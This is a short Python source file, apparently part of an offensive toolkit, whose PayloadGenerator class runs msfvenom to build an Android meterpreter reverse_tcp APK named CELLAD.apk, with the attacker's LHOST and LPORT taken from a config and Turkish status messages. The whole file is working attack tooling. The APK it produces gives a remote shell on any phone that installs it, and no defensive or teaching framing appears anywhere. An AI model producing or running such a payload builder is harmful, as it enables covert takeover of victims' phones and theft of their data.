import subprocess
import os

class PayloadGenerator:
    def __init__(self, config):
        self.config = config
    
    def generate(self):
        print("[+] APK üretiliyor...")
        os.makedirs('payloads', exist_ok=True)
        try:
            subprocess.run([
                'msfvenom',
                '-p', 'android/meterpreter/reverse_tcp',
                f'LHOST={self.config.get("LHOST", "0.0.0.0")}',
                f'LPORT={self.config.get("LPORT", "4444")}',
                '-o', 'payloads/CELLAD.apk'
            ], check=True)
            print("[+] APK oluşturuldu: payloads/CELLAD.apk")
        except Exception as e:
            print(f"[!] Hata: {e}")
